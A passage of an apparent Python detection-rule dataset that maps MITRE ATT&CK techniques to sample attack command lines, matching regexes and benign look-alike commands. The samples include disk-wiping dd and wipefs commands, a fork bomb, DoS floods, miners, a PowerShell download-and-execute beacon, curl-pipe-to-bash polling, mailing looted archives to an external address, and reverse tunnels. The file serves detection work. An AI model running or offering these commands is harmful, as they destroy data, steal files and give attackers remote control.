                'slackdump -export corp.zip',
                '^\\S*slackdump(\\.exe)?\\s.*-(export|dump|list-channels)\\b',
                ''),
               ('teamfiltration_exfil',
                'TeamFiltration.exe --outpath C:\\out --exfil --teams --cookie-dump cookies.txt',
                '^\\S*teamfiltration(\\.exe)?\\s.*--exfil\\b',
                '')],
 'T1213.006': [('mysqldump_all_to_temp',
                'mysqldump -u root -pS3cr3t --all-databases --result-file=/tmp/.db.sql',
                '^\\S*mysqldump(\\.exe)?\\b(?=.*--all-databases)(?=.*(/tmp/|/dev/shm/|/var/tmp/|\\\\temp\\\\|\\\\Users\\\\Public\\\\|\\\\ProgramData\\\\))',
                ''),
               ('pg_dumpall_to_temp',
                'pg_dumpall -h 10.0.0.15 -U postgres -f /dev/shm/.pg.sql',
                '^\\S*pg_dumpall(\\.exe)?\\s.*(-f\\s*|--file=|>\\s*)(/tmp/|/dev/shm/|/var/tmp/)',
                '')],
 'T1557.001': [('responder_listen',
                'python3 Responder.py -I eth0 -wdv',
                'responder\\.py\\b.*\\s-I\\s+\\S+',
                ''),
               ('inveigh_ps',
                'powershell.exe -ep bypass -c "Import-Module .\\Inveigh.ps1; Invoke-Inveigh '
                '-ConsoleOutput Y -NBNS Y -mDNS Y -FileOutput Y"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*Invoke-Inveigh\\b',
                ''),
               ('ntlmrelayx_targets',
                'python3 ntlmrelayx.py -tf targets.txt -smb2support -socks',
                'ntlmrelayx(\\.py)?\\s.*-(t|tf)\\s+\\S+',
                '')],
 'T1557.002': [('arpspoof_target',
                'arpspoof -i eth0 -t 10.0.0.5 10.0.0.1',
                '^\\S*arpspoof\\s.*-t\\s+\\S+',
                ''),
               ('ettercap_arp_mitm',
                'ettercap -T -q -i eth0 -M arp:remote /10.0.0.1// /10.0.0.5//',
                '^\\S*ettercap\\s.*-M\\s*arp',
                ''),
               ('bettercap_arp_spoof',
                'bettercap -iface eth0 -eval "set arp.spoof.targets 10.0.0.5; arp.spoof on; '
                'net.sniff on"',
                '^\\S*bettercap\\s.*arp\\.spoof\\s+on',
                '')],
 'T1557.003': [('mitm6_dhcpv6',
                'mitm6 -d corp.example -i eth0',
                '^\\S*mitm6(\\.py)?\\s.*-d\\s+\\S+',
                ''),
               ('bettercap_dhcp6_spoof',
                'bettercap -iface eth0 -eval "set dhcp6.spoof.domains corp.example; dhcp6.spoof '
                'on"',
                '^\\S*bettercap\\s.*dhcp6\\.spoof\\s+on',
                ''),
               ('yersinia_dhcp_attack',
                'yersinia dhcp -attack 2 -interface eth0',
                '^\\S*yersinia\\s+dhcp\\s.*-attack\\s+\\d',
                '')],
 'T1557.004': [('airbase_ng_rogue_ap',
                'airbase-ng -e CorpWiFi -c 6 -P -C 30 wlan0mon',
                '^\\S*airbase-ng\\s.*-e\\s+\\S+',
                ''),
               ('hostapd_mana', 'hostapd-mana /tmp/mana.conf', '^\\S*hostapd-mana\\s', ''),
               ('wifiphisher_essid',
                'wifiphisher -aI wlan0 -e CorpWiFi -p oauth-login',
                '^\\S*wifiphisher\\s.*-e\\s+\\S+',
                '')],
 'T1560.001': [('rar_header_password',
                'rar.exe a -r -hpS3cr3t! C:\\Users\\Public\\d.rar C:\\Users\\Public\\stage\\*',
                '^\\S*(win)?rar(\\.exe)?\\b(?=.*\\sa\\s)(?=.*\\s-hp\\S+)',
                ''),
               ('7z_password_encrypt_headers',
                '7z.exe a -tzip -pinfected -mhe=on C:\\ProgramData\\out.7z '
                'C:\\ProgramData\\stage\\',
                '^\\S*7za?(\\.exe)?\\b(?=.*\\sa\\s)(?=.*\\s-p\\S+)',
                ''),
               ('zip_password_linux',
                'zip -r -P S3cr3t /tmp/.cache/out.zip /home/jdoe/Documents',
                '^(\\S*[\\\\/])?zip(\\.exe)?\\b(?=.*\\s-P\\s+\\S+)',
                'SYNTHETIC')],
 'T1560.002': [('python_shutil_make_archive',
                'python3 -c "import '
                'shutil;shutil.make_archive(\'/tmp/.d\',\'zip\',\'/home/jdoe\')"',
                '^\\S*python[\\d.]*(\\.exe)?\\s+-c\\s.*(shutil\\.make_archive|zipfile\\.ZipFile|tarfile\\.open)',
                'SYNTHETIC'),
               ('dotnet_zipfile_createfromdirectory',
                'powershell.exe -c "Add-Type -A System.IO.Compression.FileSystem; '
                '[IO.Compression.ZipFile]::CreateFromDirectory(\'C:\\Users\\Public\\stage\',\'C:\\Users\\Public\\s.zip\')"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*ZipFile\\]::CreateFromDirectory\\(',
                '')],
 'T1602.001': [('snmpwalk_full_tree',
                'snmpwalk -v2c -c public 10.0.0.1 .1',
                '^\\S*snmp(bulk)?walk\\b(?=.*\\s-c\\s*\\S+).*\\s\\S+\\s+\\.?1(\\.3(\\.6(\\.1)?)?)?\\s*$',
                ''),
               ('snmpbulkwalk_root',
                'snmpbulkwalk -v2c -c private 198.51.100.10 1.3.6.1',
                '^\\S*snmp(bulk)?walk\\b(?=.*\\s-c\\s*\\S+).*\\s\\S+\\s+\\.?1(\\.3(\\.6(\\.1)?)?)?\\s*$',
                ''),
               ('snmp_check_enum',
                'snmp-check -c public -t 10.0.0.1',
                '^\\S*snmp-check(\\.pl)?\\s',
                '')],
 'T1602.002': [('snmpset_cisco_config_copy',
                'snmpset -v2c -c private 10.0.0.1 1.3.6.1.4.1.9.9.96.1.1.1.1.2.111 i 1 '
                '1.3.6.1.4.1.9.9.96.1.1.1.1.3.111 i 4 1.3.6.1.4.1.9.9.96.1.1.1.1.5.111 a '
                '203.0.113.7',
                '^\\S*snmpset\\s.*1\\.3\\.6\\.1\\.4\\.1\\.9\\.9\\.96\\.1\\.1\\.1\\.1\\.',
                ''),
               ('msf_cisco_config_tftp',
                'msfconsole -q -x "use auxiliary/scanner/snmp/cisco_config_tftp; set RHOSTS '
                '10.0.0.1; set COMMUNITY private; set LHOST 203.0.113.7; run"',
                '^\\S*msfconsole\\s.*auxiliary/(scanner|admin)/snmp/cisco_config_tftp',
                '')]}

COLLECTION_TWINS = {'T1056.001': [('ps_language_list',
                'powershell.exe -c Get-WinUserLanguageList',
                'checking keyboard layouts'),
               ('xinput_list', 'xinput list', 'listing input devices')],
 'T1056.002': [('ps_get_credential_export',
                'powershell.exe -c "Get-Credential -UserName corp\\svc_backup | Export-Clixml '
                'C:\\Secure\\svc.xml"',
                'admin storing service credential'),
               ('osascript_notify',
                'osascript -e \'display dialog "Backup finished" buttons {"OK"}\'',
                'script notification')],
 'T1074.001': [('robocopy_mirror_backup',
                'robocopy.exe C:\\Projects D:\\Backup\\Projects /MIR',
                'user backup'),
               ('find_delete_old_pdfs',
                'find /home/jdoe/Downloads -name "*.pdf" -mtime +30 -delete',
                'cleanup')],
 'T1074.002': [('robocopy_to_dept_share',
                'robocopy.exe D:\\Reports \\\\fs01.corp.example\\Reports$\\2026 /E',
                'publishing to department share'),
               ('scp_artifact_deploy',
                'scp build/app.tar.gz deploy@10.0.0.20:/opt/app/releases/',
                'deploying build artifact')],
 'T1114.001': [('outlook_safe_mode', 'outlook.exe /safe', 'user troubleshooting Outlook'),
               ('list_ost_files',
                'powershell.exe -c "Get-ChildItem $env:LOCALAPPDATA\\Microsoft\\Outlook\\*.ost"',
                'helpdesk checking OST size')],
 'T1114.002': [('get_mailbox_export_request',
                'powershell.exe -c "Get-MailboxExportRequest -Status Completed"',
                'admin reviewing exports')],
 'T1114.003': [('get_inboxrule',
                'powershell.exe -c "Get-InboxRule -Mailbox jdoe"',
                'admin reviewing rules'),
               ('new_inboxrule_move',
                'powershell.exe -c "New-InboxRule -Name news -Mailbox jdoe -From news@example.net '
                '-MoveToFolder jdoe:\\Newsletters"',
                'user filing rule'),
               ('clear_forwarding',
                'powershell.exe -c "Set-Mailbox -Identity jdoe -ForwardingSmtpAddress $null"',
                'admin removing forwarding')],
 'T1213.001': [('confluence_single_page',
                'curl -s -u jdoe:token https://wiki.corp.example/rest/api/content/123456',
                'fetching one page')],
 'T1213.002': [('sharepoint_search_normal',
                'curl -s --ntlm -u corp\\jdoe:pw '
                '"https://sp.corp.example/_api/search/query?querytext=\'quarterly report\'"',
                'ordinary search')],
 'T1213.003': [('git_clone_one_repo',
                'git clone https://git.corp.example/team/service.git',
                'developer cloning one repo'),
               ('gh_repo_list_default',
                'gh repo list corp-example --limit 30',
                'listing a page of repos')],
 'T1213.005': [('slack_client', 'slack.exe --startup', 'normal Slack client launch')],
 'T1213.006': [('mysqldump_scoped',
                'mysqldump --single-transaction appdb --result-file=/var/backups/appdb.sql',
                'DBA scoped backup of one DB'),
               ('pg_dumpall_backup',
                'pg_dumpall -U postgres -f /var/backups/pg/all.sql',
                'scheduled backup to backup dir'),
               ('mysqldump_all_backupdir',
                'mysqldump --all-databases --result-file=/var/backups/all.sql',
                'full backup to backup dir')],
 'T1557.001': [('nbtstat_lookup',
                'nbtstat.exe -A 10.0.0.5',
                'admin NetBIOS name lookup, no poisoning'),
               ('pip_show_impacket',
                'python3 -m pip show impacket',
                'inspecting an installed package')],
 'T1557.002': [('arp_table_view', 'arp -a', 'viewing ARP cache'),
               ('ip_neigh_show', 'ip neigh show dev eth0', 'viewing neighbor table')],
 'T1557.003': [('dhclient_renew', 'dhclient -v eth0', 'normal DHCP client lease'),
               ('ipconfig_renew', 'ipconfig.exe /renew', 'normal Windows lease renew')],
 'T1557.004': [('hostapd_legit_ap',
                'hostapd /etc/hostapd/hostapd.conf',
                'legitimate access point daemon'),
               ('airmon_check', 'airmon-ng check', 'wireless troubleshooting')],
 'T1560.001': [('7z_plain_zip_folder',
                '7z.exe a backup.zip C:\\Projects\\site',
                'user zipping one folder without password'),
               ('rar_extract',
                'rar.exe x archive.rar C:\\Users\\jdoe\\Downloads\\',
                'extracting an archive'),
               ('zip_plain', 'zip -r site.zip /var/www/site', 'plain zip, no password'),
               ('unzip_with_password',
                'unzip -P S3cr3t release.zip',
                'extracting a password-protected archive (reads, does not create)')],
 'T1560.002': [('python_zipfile_list', 'python3 -m zipfile -l release.zip', 'listing an archive'),
               ('ps_expand_archive',
                'powershell.exe -c "Expand-Archive -Path C:\\Users\\jdoe\\Downloads\\tool.zip '
                '-DestinationPath C:\\Tools"',
                'extracting a download')],
 'T1602.001': [('snmpget_uptime',
                'snmpget -v2c -c public 10.0.0.1 sysUpTime.0',
                'NMS polling one OID'),
               ('snmpwalk_ifdescr',
                'snmpwalk -v2c -c public 10.0.0.1 IF-MIB::ifDescr',
                'scoped walk of interface table')],
 'T1602.002': [('ssh_show_version',
                'ssh netadmin@10.0.0.1 show version',
                'admin checking device version'),
               ('snmpget_sysdescr',
                'snmpget -v2c -c public 10.0.0.1 1.3.6.1.2.1.1.1.0',
                'polling sysDescr')]}

COLLECTION_SKIPPED = {'T1056.003': 'Web portal capture is modified server-side web content; not visible as a process '
              'command line.',
 'T1056.004': 'Credential API hooking happens in-process (inline hooks/DLL injection); command '
              'line is not specific.',
 'T1213.004': 'CRM collection is web/API traffic from a browser or SDK; no distinctive single '
              'process command line.',
 'T1560.003': 'Custom archive/encoding is implemented in-process (e.g. XOR in malware code); no '
              'specific command-line form.'}

IMPACT_VARIANTS = {'T1485.001': [('T1485.001-aws-s3-lifecycle-expire-1day',
                'aws s3api put-bucket-lifecycle-configuration --bucket corp-backups '
                '--lifecycle-configuration '
                '\'{"Rules":[{"ID":"cleanup","Status":"Enabled","Filter":{},"Expiration":{"Days":1}}]}\'',
                '^aws(\\s+--[\\w-]+(\\s+(?!-)\\S+)?)*\\s+s3api\\s+put-bucket-lifecycle-configuration\\b.*"Expiration"\\s*:\\s*\\{\\s*"Days"\\s*:\\s*[01]\\s*\\}',
                ''),
               ('T1485.001-aws-s3-lifecycle-noncurrent-1day',
                'aws s3api put-bucket-lifecycle-configuration --bucket corp-backups '
                '--lifecycle-configuration '
                '\'{"Rules":[{"ID":"v","Status":"Enabled","Filter":{"Prefix":""},"NoncurrentVersionExpiration":{"NoncurrentDays":1}}]}\'',
                '^aws(\\s+--[\\w-]+(\\s+(?!-)\\S+)?)*\\s+s3api\\s+put-bucket-lifecycle-configuration\\b.*"NoncurrentVersionExpiration"\\s*:\\s*\\{\\s*"NoncurrentDays"\\s*:\\s*[01]\\s*[,}]',
                ''),
               ('T1485.001-az-blob-management-policy-delete-0day',
                'az storage account management-policy create --account-name corpbackups '
                '--resource-group rg-prod --policy '
                '\'{"rules":[{"enabled":true,"name":"purge","type":"Lifecycle","definition":{"actions":{"baseBlob":{"delete":{"daysAfterModificationGreaterThan":0}}},"filters":{"blobTypes":["blockBlob"]}}}]}\'',
                '^az\\s+storage\\s+account\\s+management-policy\\s+(?:create|update)\\b.*"delete"\\s*:\\s*\\{\\s*"daysAfter(?:Modification|Creation|LastAccessTime)GreaterThan"\\s*:\\s*[01]\\s*\\}',
                '')],
 'T1491.001': [('T1491.001-reg-wallpaper-from-temp',
                'reg.exe add "HKCU\\Control Panel\\Desktop" /v Wallpaper /t REG_SZ /d '
                '"C:\\Users\\victim\\AppData\\Local\\Temp\\readme_locked.bmp" /f',
                '^reg(?:\\.exe)?\\s+add\\b(?=.*Control '
                'Panel\\\\Desktop)(?=.*\\s/v\\s+Wallpaper\\b)(?=.*\\s/d\\s+"?[^"]*(?:\\\\Temp\\\\|%temp%|\\\\Users\\\\Public\\\\|\\\\ProgramData\\\\))',
                ''),
               ('T1491.001-reg-legalnotice-ransom-text',
                'reg.exe add '
                '"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v '
                'LegalNoticeText /t REG_SZ /d "All your files have been encrypted. Contact '
                'recover@mail.example to decrypt" /f',
                '^reg(?:\\.exe)?\\s+add\\b(?=.*\\\\Policies\\\\System)(?=.*\\s/v\\s+LegalNotice(?:Caption|Text)\\b)(?=.*\\s/d\\s+.*(?:encrypt|ransom|bitcoin|\\bBTC\\b|decrypt|your '
                'files))',
                ''),
               ('T1491.001-powershell-systemparametersinfo-temp-image',
                'powershell.exe -nop -c "Add-Type -TypeDefinition \'using '
                'System.Runtime.InteropServices;public class W{[DllImport(\\"user32.dll\\")]public '
                "static extern int SystemParametersInfo(int a,int b,string c,int d);}'; "
                '[W]::SystemParametersInfo(20,0,\\"$env:TEMP\\note.bmp\\",3)"',
                '^powershell(?:\\.exe)?\\b.*SystemParametersInfo\\s*\\(\\s*(?:20|0x14)\\s*,.*(?:\\$env:TEMP|\\\\Temp\\\\|\\\\AppData\\\\|\\\\Users\\\\Public\\\\)',
                'SYNTHETIC')],
 'T1491.002': [('T1491.002-bash-overwrite-webroot-hacked-by',
                'bash -c "echo \'<h1>Hacked by xTeam</h1>\' > /var/www/html/index.html"',
                '(?:hacked|defaced|owned)\\s+by\\b.*>\\s*/(?:var/www|srv/www|usr/share/nginx)/\\S*index\\.(?:html?|php)',
                'SYNTHETIC'),
               ('T1491.002-cmd-copy-staged-page-to-inetpub',
                'cmd.exe /c copy /y C:\\Users\\Public\\deface.html '
                'C:\\inetpub\\wwwroot\\index.html',
                '^cmd(?:\\.exe)?\\s+/c\\s+(?:copy|move|xcopy)\\b.*(?:\\\\Users\\\\Public\\\\|\\\\Temp\\\\|\\\\ProgramData\\\\|\\\\AppData\\\\)\\S*\\s+\\S*\\\\inetpub\\\\wwwroot\\\\(?:index|default|iisstart)\\.(?:html?|aspx?)',
                'SYNTHETIC')],
 'T1496.001': [('T1496.001-xmrig-stratum',
                'xmrig -o stratum+tcp://pool.example.net:3333 -u 4AbCdWalletAddr -p x -k '
                '--donate-level 1 --background',
                '^xmrig(?:\\.exe)?\\s+.*(?:-o\\s+|--url[=\\s]+)\\S*(?:stratum\\+|:\\d{4,5}\\b)',
                ''),
               ('T1496.001-cpuminer-minerd-stratum',
                'minerd -a cryptonight -o stratum+tcp://pool.example.net:3333 -u wallet.worker -p '
                'x -t 4',
                '^(?:minerd|cpuminer)(?:\\.exe)?\\s+.*stratum\\+(?:tcp|ssl|tls)://',
                ''),
               ('T1496.001-trex-gpu-stratum',
                't-rex.exe -a kawpow -o stratum+tcp://pool.example.net:4444 -u RWalletAddr.rig1 -p '
                'x',
                '^t-rex(?:\\.exe)?\\s+.*stratum\\+(?:tcp|ssl|tls)://',
                '')],
 'T1498.001': [('T1498.001-hping3-udp-flood',
                'hping3 --udp --flood -p 53 198.51.100.7',
                '^hping3\\b(?!.*\\s(?:-a|--spoof)\\s)(?=.*(?:--udp\\b|\\s-2\\b|--icmp\\b|\\s-1\\b))(?=.*--flood\\b)',
                ''),
               ('T1498.001-hping3-icmp-flood-large',
                'hping3 -1 --flood -d 1400 192.0.2.10',
                '^hping3\\b(?=.*(?:\\s-1\\b|--icmp\\b))(?=.*--flood\\b)(?=.*\\s-d\\s+\\d{3,})',
                ''),
               ('T1498.001-ping-flood-max-size',
                'ping -f -s 65500 192.0.2.10',
                '^ping\\b(?=.*\\s-f\\b)(?=.*\\s-s\\s*\\d{4,5}\\b)',
                '')],
 'T1498.002': [('T1498.002-hping3-spoofed-udp-to-reflector',
                'hping3 --udp -a 192.0.2.10 -p 123 --flood 198.51.100.0',
                '^hping3\\b(?=.*\\s(?:-a|--spoof)\\s+\\S+)(?=.*(?:--udp\\b|\\s-2\\b))(?=.*\\s-p\\s*(?:19|53|123|161|389|1900|11211)\\b)',
                ''),
               ('T1498.002-nping-spoofed-udp-to-reflector',
                'nping --udp -p 11211 -S 192.0.2.10 --rate 10000 -c 0 198.51.100.0/24',
                '^nping\\b(?=.*\\s-S\\s+\\S+)(?=.*--udp\\b)(?=.*\\s-p\\s*(?:19|53|123|161|389|1900|11211)\\b)',
                'SYNTHETIC')],
 'T1499.001': [('T1499.001-hping3-syn-flood',
                'hping3 -S --flood -p 80 192.0.2.10',
                '^hping3\\b(?=.*(?:\\s-S\\b|--syn\\b))(?=.*--flood\\b)',
                ''),
               ('T1499.001-hping3-syn-flood-rand-source',
                'hping3 --syn -p 443 --flood --rand-source 203.0.113.5',
                '^hping3\\b(?=.*(?:\\s-S\\b|--syn\\b))(?=.*--rand-source\\b)',
                ''),
               ('T1499.001-bash-fork-bomb',
                'bash -c ":(){ :|:& };:"',
                ':\\(\\)\\s*\\{\\s*:\\s*\\|\\s*:\\s*&\\s*\\}\\s*;\\s*:',
                '')],
 'T1499.002': [('T1499.002-slowloris',
                'slowloris 192.0.2.10 -p 80 -s 1000 --sleeptime 10',
                '^slowloris\\b(?=.*\\s-s\\s+\\d{3,})',
                ''),
               ('T1499.002-slowhttptest-slow-headers',
                'slowhttptest -c 5000 -H -i 10 -r 200 -t GET -u http://www.corp.example/ -x 24 -p '
                '3',
                '^slowhttptest\\b(?=.*\\s-[HBRX]\\b)(?=.*\\s-c\\s+\\d{3,})',
                ''),
               ('T1499.002-goldeneye-http-flood',
                'python3 goldeneye.py http://www.corp.example/ -w 50 -s 500 -m random',
                'goldeneye\\.py\\s+https?://',
                '')],
 'T1561.001': [('T1561.001-dd-zero-whole-disk',
                'dd if=/dev/zero of=/dev/sda bs=1M status=progress',
                '^dd\\s+(?!.*\\bcount=1\\b)(?=.*\\bif=/dev/(?:zero|u?random)\\b)(?=.*\\bof=/dev/(?:sd[a-z]|hd[a-z]|vd[a-z]|xvd[a-z]|nvme\\d+n\\d+|mmcblk\\d+)\\b)',
                ''),
               ('T1561.001-shred-block-device',
                'shred -n 3 -z -v /dev/sda',
                '^shred\\b.*\\s/dev/(?:sd[a-z]|hd[a-z]|vd[a-z]|xvd[a-z]|nvme\\d+n\\d+|mmcblk\\d+)\\b',
                ''),
               ('T1561.001-bash-cat-urandom-to-disk',
                'bash -c "cat /dev/urandom > /dev/sda"',
                '\\bcat\\s+/dev/(?:zero|u?random)\\s*>\\s*/dev/(?:sd[a-z]|hd[a-z]|vd[a-z]|xvd[a-z]|nvme\\d+n\\d+|mmcblk\\d+)\\b',
                '')],
 'T1561.002': [('T1561.002-dd-zero-mbr',
                'dd if=/dev/zero of=/dev/sda bs=512 count=1',
                '^dd\\s+(?=.*\\bif=/dev/(?:zero|u?random)\\b)(?=.*\\bof=/dev/(?:sd[a-z]|hd[a-z]|vd[a-z]|xvd[a-z]|nvme\\d+n\\d+|mmcblk\\d+)\\b)(?=.*\\bcount=1\\b)',
                ''),
               ('T1561.002-wipefs-all-signatures',
                'wipefs -a -f /dev/sda',
                '^wipefs\\b(?=.*(?:\\s-a\\b|\\s-af\\b|\\s-fa\\b|--all\\b))(?=.*\\s/dev/(?:sd[a-z]|hd[a-z]|vd[a-z]|xvd[a-z]|nvme\\d+n\\d+|mmcblk\\d+)\\b)',
                ''),
               ('T1561.002-sgdisk-zap-all',
                'sgdisk --zap-all /dev/nvme0n1',
                '^sgdisk\\s+.*(?:--zap-all\\b|\\s-Z\\b)',
                '')]}

IMPACT_TWINS = {'T1485.001': [('T1485.001-twin-aws-365day-retention',
                'aws s3api put-bucket-lifecycle-configuration --bucket corp-logs '
                '--lifecycle-configuration '
                '\'{"Rules":[{"ID":"retention","Status":"Enabled","Filter":{"Prefix":"logs/"},"Expiration":{"Days":365},"NoncurrentVersionExpiration":{"NoncurrentDays":90}}]}\'',
                'Admin sets a normal 1-year retention rule on a log prefix.'),
               ('T1485.001-twin-az-90day-delete',
                'az storage account management-policy create --account-name corplogs '
                '--resource-group rg-prod --policy '
                '\'{"rules":[{"enabled":true,"name":"age-out","type":"Lifecycle","definition":{"actions":{"baseBlob":{"delete":{"daysAfterModificationGreaterThan":90}}},"filters":{"blobTypes":["blockBlob"]}}}]}\'',
                'Standard 90-day blob age-out policy.')],
 'T1491.001': [('T1491.001-twin-reg-wallpaper-windows-web',
                'reg.exe add "HKCU\\Control Panel\\Desktop" /v Wallpaper /t REG_SZ /d '
                '"C:\\Windows\\Web\\Wallpaper\\Windows\\img0.jpg" /f',
                'IT resets wallpaper to the stock Windows image.'),
               ('T1491.001-twin-reg-legalnotice-banner',
                'reg.exe add '
                '"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v '
                'LegalNoticeText /t REG_SZ /d "Authorized use only. Activity may be monitored." /f',
                'Corporate logon banner.')],
 'T1491.002': [('T1491.002-twin-bash-deploy-build',
                'bash -c "cp /srv/build/release/index.html /var/www/html/index.html"',
                'Normal site deploy from build output.'),
               ('T1491.002-twin-cmd-copy-release',
                'cmd.exe /c copy /y D:\\build\\release\\index.html '
                'C:\\inetpub\\wwwroot\\index.html',
                'IIS content deploy from release folder.')],
 'T1496.001': [('T1496.001-twin-stress-ng-benchmark',
                'stress-ng --cpu 4 --timeout 60s --metrics-brief',
                'Planned CPU burn-in/benchmark.'),
               ('T1496.001-twin-python-training',
                'python.exe train.py --epochs 10 --gpus 4 --data '
                '\\\\fs01.corp.example\\datasets\\imgs',
                'Legitimate GPU training job.')],
 'T1498.001': [('T1498.001-twin-ping-count',
                'ping -c 4 -s 56 192.0.2.10',
                'Ordinary reachability check.'),
               ('T1498.001-twin-hping3-udp-probe',
                'hping3 --udp -p 53 -c 1 198.51.100.53',
                'Single UDP probe to a DNS server.')],
 'T1498.002': [('T1498.002-twin-nping-udp-no-spoof',
                'nping --udp -p 53 -c 1 198.51.100.53',
                'Single unspoofed UDP probe.')],
 'T1499.001': [('T1499.001-twin-hping3-syn-probe',
                'hping3 -S -p 443 -c 3 192.0.2.10',
                'Three SYN probes to test a firewall rule.')],
 'T1499.002': [('T1499.002-twin-ab-small-loadtest',
                'ab -n 100 -c 5 http://www.corp.example/',
                'Small ApacheBench smoke test.')],
 'T1561.001': [('T1561.001-twin-dd-iso-to-usb',
                'dd if=ubuntu-24.04-desktop-amd64.iso of=/dev/sdb bs=4M status=progress oflag=sync',
                'Writing an installer ISO to a USB stick.'),
               ('T1561.001-twin-shred-single-file',
                'shred -u -z /home/u123/old_key.pem',
                'Securely removing one file, not a device.')],
 'T1561.002': [('T1561.002-twin-dd-mbr-backup',
                'dd if=/dev/sda of=/root/mbr.bak bs=512 count=1',
                'Backing up the MBR (reads disk, writes file).'),
               ('T1561.002-twin-wipefs-list',
                'wipefs /dev/sda',
                'Listing filesystem signatures only.'),
               ('T1561.002-twin-sgdisk-print',
                'sgdisk --print /dev/nvme0n1',
                'Printing the GPT partition table.')]}

IMPACT_SKIPPED = {'T1496.002': 'Bandwidth hijacking (proxyware) only identifiable by commercial product names; '
              'generic proxy cmdlines are high-FP.',
 'T1496.003': "SMS pumping is API/web traffic against the victim's SMS service; no host command "
              'line.',
 'T1496.004': 'review: the Bedrock invocation-logging deletion variant is defense impairment, not '
              'resource hijacking, and the remaining GPU-fleet launch variant alone is below the '
              '2-variant minimum (and is closer to T1496.001)',
 'T1499.003': 'Application exhaustion floods are expensive app requests indistinguishable from '
              'normal clients in one cmdline.',
 'T1499.004': 'Application/system exploitation DoS is payload-specific network traffic, not a '
              'process command line.',
 'T1565.001': 'Stored data manipulation is file/DB content edits by normal tools; no specific '
              'single-cmdline pattern.',
 'T1565.002': 'Transmitted data manipulation happens in-flight (MITM/proxy); not visible as a '
              'distinctive command line.',
 'T1565.003': 'Runtime data manipulation occurs inside process memory/display logic; no '
              'command-line signal.'}

C2_VARIANTS = {'T1001.002': [('steghide_embed',
                'steghide embed -cf cover.jpg -ef cmds.txt -p s3cr3t',
                '^(?:\\S*[\\\\/])?steghide(?:\\.exe)?\\b(?=.*\\s(?:--)?(?:embed|extract)(?=\\s|$))',
                ''),
               ('steghide_extract',
                'steghide extract -sf banner.jpg -p s3cr3t -xf /tmp/.c',
                '^(?:\\S*[\\\\/])?steghide(?:\\.exe)?\\b(?=.*\\s(?:--)?extract\\b)(?=.*\\s(?:-sf|--stegofile)\\s)',
                ''),
               ('outguess_embed',
                'outguess -k s3cr3t -d cmds.txt in.jpg out.jpg',
                '^(?:\\S*[\\\\/])?outguess\\b(?=.*\\s-(?:d\\s+\\S+|r\\b))',
                '')],
 'T1071.001': [('powershell_webclient_iex_beacon_loop',
                'powershell.exe -nop -w hidden -c "while($true){IEX (New-Object '
                'Net.WebClient).DownloadString(\'http://203.0.113.40/t\');Start-Sleep 60}"',
                '^(?:\\S*[\\\\/])?(?:powershell|pwsh)(?:\\.exe)?\\b(?=.*\\bwhile\\b)(?=.*\\b(?:DownloadString|Invoke-WebRequest|iwr|Invoke-RestMethod|irm)\\b)(?=.*\\b(?:IEX|Invoke-Expression)\\b)(?=.*\\b(?:Start-Sleep|sleep)\\b)',
                ''),
               ('bash_curl_pipe_shell_poll_loop',
                'bash -c "while true; do curl -s http://203.0.113.40/c | bash; sleep 30; done"',
                '^(?:\\S*[\\\\/])?(?:ba|z|da)?sh\\b(?=.*\\bwhile\\b)(?=.*\\b(?:curl|wget)\\b)(?=.*\\|\\s*(?:\\S*/)?(?:ba|z|da)?sh\\b)(?=.*\\bsleep\\b)',
                'SYNTHETIC')],
 'T1071.002': [('ftp_exe_script_file',
                'ftp.exe -i -n -s:C:\\Users\\Public\\f.txt 203.0.113.50',
                '^(?:\\S*[\\\\/])?ftp(?:\\.exe)?\\b(?=.*\\s-s:\\S)',
                ''),
               ('tftp_binary_get',
                'tftp.exe -i 203.0.113.50 GET nc.exe',
                '^(?:\\S*[\\\\/])?tftp(?:\\.exe)?\\b(?=.*\\s-i\\b)(?=.*\\sGET\\s)',
                '')],
 'T1071.003': [('swaks_attach_external',
                'swaks --to drop@mail.example.net --from it@corp.example --server 203.0.113.60 '
                '--attach @/tmp/loot.tgz',
                '^(?:\\S*[\\\\/])?swaks\\b(?=.*\\s--attach\\s)(?=.*\\s(?:--to|-t)\\s)',
                ''),
               ('sendemail_attach_external',
                'sendemail -f it@corp.example -t drop@mail.example.net -u report -m data -a '
                '/tmp/loot.tgz -s 203.0.113.60:587',
                '^(?:\\S*[\\\\/])?sendemail(?:\\.pl)?\\b(?=.*\\s-a\\s)(?=.*\\s-t\\s)',
                '')],
 'T1071.005': [('mosquitto_sub_pipe_shell',
                'sh -c "mosquitto_sub -h 203.0.113.70 -t dev/9f2/cmd | sh"',
                '^(?:\\S*[\\\\/])?(?:ba|z|da)?sh\\b(?=.*\\bmosquitto_sub\\b[^|]*\\|\\s*(?:\\S*/)?(?:ba|z|da)?sh\\b)',
                'SYNTHETIC'),
               ('recon_pipe_mosquitto_pub',
                'bash -c "id | mosquitto_pub -h 203.0.113.70 -t dev/9f2/out -s"',
                '^(?:\\S*[\\\\/])?(?:ba|z|da)?sh\\b(?=.*\\b(?:id|whoami|hostname|uname|cat\\s+/etc/(?:passwd|shadow))\\b[^|]*\\|\\s*mosquitto_pub\\b)',
                'SYNTHETIC')],
 'T1090.001': [('netsh_portproxy_add_v4tov4',
                'netsh.exe interface portproxy add v4tov4 listenport=4444 listenaddress=0.0.0.0 '
                'connectport=3389 connectaddress=10.0.5.20',
                '^(?:\\S*[\\\\/])?netsh(?:\\.exe)?\\b(?=.*\\sportproxy\\b)(?=.*\\s(?:add|set)\\s+v4tov[46]\\b)',
                ''),
               ('socat_tcp_listen_fork_relay',
                'socat TCP-LISTEN:8443,fork,reuseaddr TCP:10.0.5.20:3389',
                '^(?:\\S*[\\\\/])?socat\\b(?=.*\\sTCP[46]?-LISTEN:\\d+)(?=.*\\sTCP[46]?:[^\\s,:]+:\\d+)',
                '')],
 'T1090.002': [('ssh_reverse_remote_forward',
                'ssh -fN -R 8080:localhost:80 tunnel@203.0.113.20',
                '^(?:\\S*[\\\\/])?ssh(?:\\.exe)?\\b(?=.*\\s-[a-zA-Z46]*(?-i:R)\\s*(?:\\d|[\\w.\\[\\]:*-]*:\\d))',
                ''),
               ('plink_reverse_rdp_forward',
                'C:\\Users\\Public\\plink.exe -ssh -batch -pw P@ssw0rd -R '
                '203.0.113.20:3390:127.0.0.1:3389 tunnel@203.0.113.20',
